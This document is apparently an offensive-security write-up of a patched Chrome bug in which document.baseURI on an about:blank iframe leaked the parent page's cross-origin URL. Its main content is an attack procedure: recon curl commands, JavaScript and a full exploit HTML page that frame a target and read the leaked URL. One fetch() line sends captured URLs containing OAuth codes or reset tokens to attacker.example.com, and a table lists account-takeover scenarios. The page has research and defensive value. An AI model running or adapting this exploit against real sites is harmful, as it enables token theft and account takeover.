# Chrome about:blank baseURI URL Leakage

## Overview

Blink `Document::BaseURL()` bug (`crbug.com/751329`): `document.baseURI` on `about:blank` frame returned parent document's URL instead of `about:blank`. `about:blank` relaxes SOP access → `baseURI` readable cross-origin → but returned wrong (parent's) URL including query params and hash. Result: framing target page + navigating its child iframe to `about:blank` → read full cross-origin URL including tokens. Patched Chrome 105 (August 2022).

---

## Indicators of Vulnerability

- Target frameable: no `X-Frame-Options` or restrictive `frame-ancestors` CSP
- Target contains at least one `<iframe>` (required for `contentWindow[0]`)
- Sensitive data in URL: OAuth codes, session IDs, reset tokens, API keys

```bash
# Check framing restrictions
curl -sI https://target.example.com/ | grep -iE "x-frame-options|frame-ancestors"

# Identify pages with iframes
curl -s https://target.example.com/ | grep -i "<iframe"

# Identify URLs with sensitive tokens in query/fragment
# Look for: token=, code=, session=, sid=, key= in OAuth callbacks, reset flows
```

---

## Variant 1: Direct about:blank Navigation to Leak Parent URL

### Root Cause

```cpp
// TODO(tkent): Referring to ParentDocument() is not correct.
// See crbug.com/751329.
if (Document* parent = ParentDocument())
    return parent->BaseURL();
```

`about:blank` relaxes SOP controls → `document.baseURI` readable cross-origin → but returns parent's URL.

### Prerequisites

- Target frameable (no `X-Frame-Options` / `frame-ancestors`)
- Target contains `<iframe>` so `contentWindow[0]` valid
- Sensitive data in target URL

### Example

```html
<!-- Embed target page containing its own child iframe -->
<iframe src="https://target.example.com/page-with-iframe" id="x"></iframe>
```

```javascript
// Navigate child iframe to about:blank — triggers baseURI bug
x.contentWindow[0].location = 'about:blank';

// Read leaked URL after navigation
setTimeout(() => {
    let leaked = x.contentWindow[0].document.baseURI;
    // leaked == "https://target.example.com/oauth?code=secret123&state=abc"
    fetch('https://attacker.example.com/log?url=' + encodeURIComponent(leaked));
}, 1000);
```

**Recon:**

```http
GET /oauth/callback HTTP/1.1
Host: target.example.com

HTTP/1.1 200 OK
Content-Type: text/html
# No X-Frame-Options — frameable
# No CSP frame-ancestors — frameable
```

```http
GET /log?url=https%3A%2F%2Ftarget.example.com%2Foauth%3Fcode%3Dsecret123%26state%3Dabc HTTP/1.1
Host: attacker.example.com
```

---

## Variant 2: Systematic Property Enumeration to Discover baseURI Leak

### Methodology

Enumerate cross-origin accessible properties on `about:blank` frames (e.g., via PortSwigger Hackability Inspector):

```javascript
let frame = document.querySelector('iframe');
frame.contentWindow.location = 'about:blank';

setTimeout(() => {
    for (let prop in frame.contentWindow.document) {
        try {
            let val = frame.contentWindow.document[prop];
            if (val && typeof val === 'string' && val.startsWith('http')) {
                console.log(prop, val);
                // baseURI surfaces here with parent URL instead of "about:blank"
            }
        } catch (e) { /* cross-origin block — skip */ }
    }
}, 500);
```

`document.baseURI` on `about:blank` frame returns parent frame's URL = anomaly to exploit. Once confirmed, apply Variant 1.

---

## Attack Scenarios

| Scenario | Target URL Pattern | Data Leaked |
|---|---|---|
| OAuth auth code theft | `oauth.target.example.com/callback?code=xxx&state=yyy` | Auth code → account takeover |
| Session exfiltration | `app.target.example.com/dashboard?sid=xxx` | Session identifier |
| Password reset token theft | `auth.target.example.com/reset?token=xxx` | Reset token |
| API key leakage | `app.target.example.com/setup?key=xxx` | API/integration key |

---

## Validation and Impact Demonstration

### CONFIRM

```bash
curl -sI https://target.example.com/oauth/callback | grep -iE "x-frame-options|frame-ancestors"
# No output = frameable

curl -s https://target.example.com/oauth/callback | grep -i "<iframe"
# Output = iframe present
```

### EXPLOIT

```html
<!DOCTYPE html>
<html>
<body>
  <iframe src="https://target.example.com/page-with-iframe" id="x"
          onload="exploit()"></iframe>

  <script>
    function exploit() {
      document.getElementById('x').contentWindow[0].location = 'about:blank';

      setTimeout(() => {
        let leaked = document.getElementById('x').contentWindow[0].document.baseURI;
        // "https://target.example.com/oauth?code=SECRET&state=CSRF_TOKEN"
        fetch('/log?url=' + encodeURIComponent(leaked));
        document.body.innerText = 'Leaked: ' + leaked;
      }, 1000);
    }
  </script>
</body>
</html>
```

### POC

Attacker server receives leaked URL with sensitive tokens in request log.

---

## Key Takeaways

- 5-year-old unresolved TODO in Blink's `Document::BaseURL()` — patched Chrome 105 (Aug 2022).
- Requires target to be frameable AND contain at least one child iframe.
- `about:blank` navigation already known for CSP bypass (dangling markup); `baseURI` leak was novel escalation enabling cross-origin URL exfiltration.
- Systematic property enumeration on `about:blank` frames (Hackability Inspector) = effective discovery technique for this vulnerability class.
- Impact P2: OAuth code theft, session token theft, reset token theft → account takeover when sensitive data in URLs.
